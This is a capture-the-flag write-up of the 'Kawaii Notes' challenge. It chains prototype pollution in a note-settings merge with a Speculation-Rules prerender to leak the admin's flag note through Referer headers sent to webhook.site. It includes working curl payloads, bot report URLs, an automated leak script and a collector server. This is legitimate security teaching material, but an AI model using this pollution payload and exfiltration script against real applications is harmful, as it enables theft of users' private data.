# Kawaii Notes

## Summary

prototype pollution through the note settings (the key filter only looks at the first part of the key) gives me `Object.prototype.coverUrl` in the whole process. after that a Speculation-Rules prerender of /search makes the admin bot load this cover image only when the flag note `startsWith` my prefix, and the Referer of the hit says which prefix matched

![notes ui](img/kawaii-notes/screen1.png)

## Code analysis

the body of `PATCH /note/:id/settings` goes in validateSettings, each key is split on `.` and deep merged by reconcile (src/utils/merge.js)

```js
const UNSAFE_KEYS = ['__proto__', 'constructor', 'prototype', 'toString', 'valueOf', 'hasOwnProperty'];

function reconcile(target, source) {
  for (const key of Object.keys(source)) {
    const val = source[key];
    if (val !== null && typeof val === 'object' && !Array.isArray(val) && key in target) {
      reconcile(target[key], val);
    } else {
      target[key] = val;
    }
  }
  return target;
}
```

look where each check is done, the blacklist only runs on `parts[0]`, the rest of the parts are just compared with `__proto__`

```js
if (UNSAFE_KEYS.includes(parts[0])) continue;
if (parts.some(p => p === '__proto__')) continue;
```

a new note has `settings = { display: {...} }`, and `key in target` is also true for inherited keys. `display.constructor.prototype.coverUrl` walks display, Object, `Object.prototype`, and my string becomes `Object.prototype.coverUrl` for the whole process

where's the flag? first note of the admin (src/db.js). and search is a prefix match over the notes of the user

```js
return userNotes.filter(n => n.content.startsWith(prefix));
```

/search renders `view.coverUrl`, but only when there's at least one result (src/views/search.ejs)

```html
<% if (view.coverUrl) { %>
  <img data-cover="<%= view.coverUrl %>" class="results-cover" alt=""
       decoding="sync" referrerpolicy="unsafe-url" width="1" height="1">
<% } %>
```

`Object.assign({}, DEFAULT_VIEW)` builds view and DEFAULT_VIEW has no coverUrl of its own, after the pollution it inherits mine. for the admin, `/search?q=P` contains the image only if one of his notes starts with P

![search results](img/kawaii-notes/screen2.png)

data-cover is not a src in fact, app.js copies it only when the page is prerendering (src/public/js/app.js)

```js
(function () {
  if (document.prerendering) {
    document.querySelectorAll('[data-cover]').forEach(function (el) {
      el.src = el.dataset.cover;
    });
  }
})();
```

starting that prerender, the app does it for me. `?sr=` is copied in a `Speculation-Rules` header (src/middleware/headers.js), and /api/view-hints answers with a ruleset that prerenders `/search?q=...` with `eagerness: 'immediate'` (src/routes/manifest.js)

a page served with `Speculation-Rules: "/api/view-hints?q=P"` then gets chrome to prerender /search?q=P and app.js sets the src. the image can go to any server since the csp is `img-src 'self' http: https:`, and `referrerpolicy="unsafe-url"` beats the `Referrer-Policy: same-origin` of the page, so the request carries `Referer: <origin>/search?q=P`

one trap left, the bot sets its session cookie on `config.CHALLENGE_HOST`, which is `localhost` (src/bot.js)

```js
await page.setCookie({ name: 'session', value: cachedSession, domain: config.CHALLENGE_HOST, path: '/', ... });
```

i lost more time on this one than on all the rest lol, with the public url the bot isn't logged in and guard bounces every page, the url for /report must be `http://localhost:3000/...`

## Steps to reproduce

1. register, create a note

```bash
~ ❯ B=https://kawaii-ea1c6f3fbd4e5f5b.challsb.nitectf.com
~ ❯ curl -s -c jar -b jar -o /dev/null -w '%{http_code} %{redirect_url}\n' "$B/register" --data 'username=miau40&password=leek123456'
302 https://kawaii-ea1c6f3fbd4e5f5b.challsb.nitectf.com/notes
~ ❯ nid=$(curl -s -c jar -b jar -o /dev/null -w '%{redirect_url}' "$B/notes/new" --data 'title=hi&content=hello' | grep -oE '[0-9a-f-]{36}'); echo $nid
9aa115d8-de47-46bb-8033-9700afcbedc4
```

2. pollute `Object.prototype.coverUrl` with the collector url, my own search shows it right away

```bash
~ ❯ curl -s -b jar -o /dev/null -w 'patch %{http_code}\n' -X PATCH "$B/note/$nid/settings" \
      -H 'Content-Type: application/json' \
      --data '{"display.constructor.prototype.coverUrl":"https://webhook.site/<token>"}'
patch 200
~ ❯ curl -s -b jar "$B/search?q=hello" | grep -o 'data-cover="[^"]*"'
data-cover="https://webhook.site/<token>"
```

3. before leaking anything, check the channel on a value we know, the Groceries note of the admin starts with oat, so the bot gets an internal page that prerenders /search?q=oat

```bash
~ ❯ curl -s -o /dev/null -w 'report %{http_code}\n' -X POST "$B/report" \
      --data-urlencode 'url=http://localhost:3000/notes?sr=%22%2Fapi%2Fview-hints%3Fq%3Doat%22'
report 200
```

```text
collector hit, referer http://localhost:3000/search?q=oat
```

`sec-fetch-dest` is image on the collector side, so it's the prerender in the bot that loaded it

![webhook referer leak](img/kawaii-notes/screen3.png)

4. from `nite{`, each visit tries around ten candidate chars in the `sr` header, more doesn't fit under 256 chars and chrome won't keep many more prerenders active anyway. the referer of the hit gives the char, then you go again until `}`. in the charset the letters come first, more or less in english frequency order, then `_`, the digits and `}` at the end

a dozen positions times a few reports each, no way i do that by hand, leak.js sends the batches to /report and polls webhook.site for the referers

```js
const base="https://kawaii-ea1c6f3fbd4e5f5b.challsb.nitectf.com";
const int="http://localhost:3000";
const uuid="880e97ca-49da-443c-b854-000d0ef6a004";
const charset=process.env.CS||"etaoinsrhldcumpgybfvkwzxjq_0123456789}";
let known=process.env.KNOWN||"nite{";
const sleep=ms=>new Promise(r=>setTimeout(r,ms));

function ruleLen(ps){return ps.map(p=>`"/api/view-hints?q=${encodeURIComponent(p)}"`).join(",").length}

async function submit(ps){
  const rules=ps.map(p=>`"/api/view-hints?q=${encodeURIComponent(p)}"`).join(",");
  const page=int+"/notes?sr="+encodeURIComponent(rules);
  await fetch(base+"/report",{method:"POST",headers:{"Content-Type":"application/x-www-form-urlencoded"},body:"url="+encodeURIComponent(page)}).catch(()=>{});
}
async function refs(){
  try{
    const r=await fetch(`https://webhook.site/token/${uuid}/requests?sorting=newest&per_page=50`,{headers:{Accept:"application/json"}});
    const d=await r.json();
    return (d.data||[]).map(e=>{let ref=(e.headers||{}).referer; if(Array.isArray(ref))ref=ref[0]; return [e.uuid,ref];});
  }catch{return null}
}
function batches(pre){
  const cs=[...charset]; let i=0; const out=[];
  while(i<cs.length){
    const b=[];
    while(i<cs.length){ if(ruleLen([...b,pre+cs[i]])>250 && b.length) break; b.push(pre+cs[i]); i++; }
    out.push(b);
  }
  return out;
}
(async()=>{
  const seen=new Set();
  const first=await refs(); if(first) for(const [u] of first) seen.add(u);
  while(!known.endsWith("}") && known.length<90){
    let found=null;
    for(const batch of batches(known)){
      await submit(batch);
      const dl=Date.now()+30000;
      while(Date.now()<dl && !found){
        await sleep(3000);
        const cur=await refs(); if(!cur) continue;
        for(const [u,ref] of cur){
          if(seen.has(u)||!ref){ seen.add(u); continue; }
          seen.add(u);
          const q=new URLSearchParams(new URL(ref).search).get("q")||"";
          if(q.length===known.length+1 && q.startsWith(known)) found=q.slice(-1);
        }
        if(found) break;
      }
      if(found) break;
      await sleep(2000);
    }
    if(!found){ console.log("stuck at",known); break; }
    known+=found; console.log(known);
  }
})();
```

```js
const http=require('http');
const fs=require('fs');
const log='hits.log';
http.createServer((req,res)=>{
  const line=new Date().toISOString().slice(11,23)+' '+req.url+' referer '+(req.headers.referer||'-')+'\n';
  fs.appendFileSync(log,line); process.stdout.write(line);
  res.writeHead(200,{'Content-Type':'image/png','Access-Control-Allow-Origin':'*'}); res.end('x');
}).listen(9999,'127.0.0.1',()=>console.log('up on 9999'));
```

```bash
~/nite/kawaii ❯ node leak.js
```

```text
nite{l
nite{l0
nite{l0l
nite{l0l_
...
nite{...}
```
